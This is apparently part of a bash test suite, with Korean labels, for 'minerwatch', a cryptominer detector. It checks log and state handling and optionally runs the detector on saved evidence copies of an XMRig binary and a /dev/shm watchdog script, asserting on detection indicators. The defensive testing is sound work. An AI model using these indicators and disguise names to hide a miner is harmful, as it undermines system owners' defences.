echo "[24] 깨진 minerwatch.weak 줄은 버리고 나머지는 지킨다"
case_env wbad; mw "$T/find.weak"; printf '1 2\t/x/broken\nabc\t/x/also\n' >> "$MINERWATCH_LOGDIR/minerwatch.weak"; mw "$T/find.weak"
chk "참고 메일 늘지 않음 (1 통)" "[ \$(nm \$MW_MAILLOG) = 1 ]"
chk "좋은 줄 2 개 유지, 깨진 줄 사라짐" "[ \$(nm \$MINERWATCH_LOGDIR/minerwatch.weak) = 2 ] && ! grep -qF broken \$MINERWATCH_LOGDIR/minerwatch.weak"

echo "[25] --seed-weak 화면 : 강한 징후가 있으면 알린다"
case_env seed2; out=$(mw "$T/find.mixed" --seed-weak); chk "강한 징후 경고 줄" "[[ \"\$out\" == *'강한 징후가 있다'* ]]"
case_env seed3; out=$(mw "$T/find.weak" --seed-weak); chk "약만이면 경고 없음" "[[ \"\$out\" != *'강한 징후가 있다'* ]]"

echo "[26] 2 라운드 형식 상태 (clear_runs 없음) 에서 시작"
case_env r2fmt; mkdir -p "$MINERWATCH_LOGDIR"
printf 'sig=\nlast_mail=%s\nlast_sig=Bdeadbeef\nweak_seen=\nd_seen=\nlogin_cursor=\nlogin_err=\n' "$(date +%s)" > "$MINERWATCH_LOGDIR/minerwatch.state"
mw "$T/find.tool"; chk "exit 0, 강 1 통, clear_runs=0 기록" "[ \$? = 0 ] && [ \$(nm \$MW_MAILLOG) = 1 ] && grep -q '^clear_runs=0' \$MINERWATCH_LOGDIR/minerwatch.state"

EV=/Data_ssd/LOG/security-20261009
if [ -r "$EV/rcu-sched.bin" ] && [ -r "$EV/dev-shm-sshd.watchdog.sh" ]; then
   echo "[16] (선택) 10 월 실물 증거 사본 : 둘 다 강"
   case_env ev; printf '%s\n' "$EV/rcu-sched.bin" "$EV/dev-shm-sshd.watchdog.sh" > "$T/find.ev"; out=$(mw "$T/find.ev" --status)
   chk "XMRig : 실행 ELF + 채굴 문자열" "[[ \"\$out\" == *'rcu-sched.bin  ('*'실행 ELF'* && \"\$out\" == *'rcu-sched.bin  ('*'채굴 문자열'* ]]"
   chk "watchdog : 숨은 임시 경로" "[[ \"\$out\" == *'dev-shm-sshd.watchdog.sh  ('*'숨은 임시 경로'* ]]"
   chk "참고 절 없음" "[[ \"\$out\" != *'참고 (채굴기'* ]]"
else echo "[16] (건너뜀) 10 월 증거 사본 없음"; fi
rm -rf "$T"; echo "minerwatch : pass $pass / fail $fail"; [ $fail = 0 ]
